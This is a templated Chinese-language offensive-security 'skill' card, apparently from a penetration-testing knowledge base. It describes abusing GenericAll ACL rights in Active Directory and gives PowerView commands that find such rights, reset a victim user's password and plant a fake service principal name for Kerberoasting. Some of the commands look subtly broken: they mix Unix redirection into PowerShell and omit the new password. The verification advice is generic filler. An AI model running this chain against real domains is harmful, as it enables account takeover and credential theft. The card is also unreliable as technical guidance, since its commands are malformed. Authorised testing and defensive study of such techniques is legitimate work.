---
title: "ACL 滥用：GenericAll"
severity: medium
product: ""
versions: ""
ports: ""
keywords: "acl,滥用,genericall,next-gen,ad,acl-genericall,md,genericall｜内网ad攻击·域控支配阶段｜acl,域控支配阶段,——,实操命令链"
entry: "- 命令输出与预期一致（exit=0 / 返回数据结构完整）"
verified: false
sources: "HACKSEEK · next-gen/ad/acl-genericall.md"
---

# ACL 滥用：GenericAll

> 域：内网AD攻击 · 阶段：域控支配 · 难度：进阶
> 定位：ACL 滥用：GenericAll（域控支配阶段）—— 实操命令链

## 目标与场景
在授权内网测试中完成「ACL 滥用：GenericAll」。ACL 边缘权限即攻击路径：BloodHound 找边打边。

## 前置条件
- 已获书面授权（目标/范围/时间窗）
- 工作目录可写，工具链可用（见核心命令）
- 记录每步输出到现场记录文件

## 操作步骤
1. 核对授权范围与本条技能的适用性
2. 准备环境与目标信息（前置条件逐项确认）
3. 按核心命令从轻到重逐条执行，观察输出
4. 按验证方法确认效果，失败查『常见失败与修正』

## 核心命令
```bash
Get-DomainObjectAcl -ResolveGUIDs 2>/dev/null | findstr GenericAll
# GenericAll on user → 改密码/SetSPN
Set-DomainObjectPassword -Identity victim 2>/dev/null; Set-DomainObject -Identity u -Set @{'serviceprincipalname'='x/x'}
```

## 验证方法
- 命令输出与预期一致（exit=0 / 返回数据结构完整）
- 把关键输出原文贴进测试记录，标注时间与来源

## 常见失败与修正
- 编码/引号问题：Windows 命令注意单引号路径与 -gt/-eq 比较
- 网络受限：先探测出网与 DNS，再判断是否需要代理

## 防守视角（检测与加固）
- 对应攻击面收敛：最小权限 + 日志留存该类操作痕迹
- 对核心命令中的探测行为建立告警基线

## 关联检索
- 用 skill_search 检索：acl-genericall
- 用 skill_search 检索：内网
- 用 skill_search 检索：域控支配
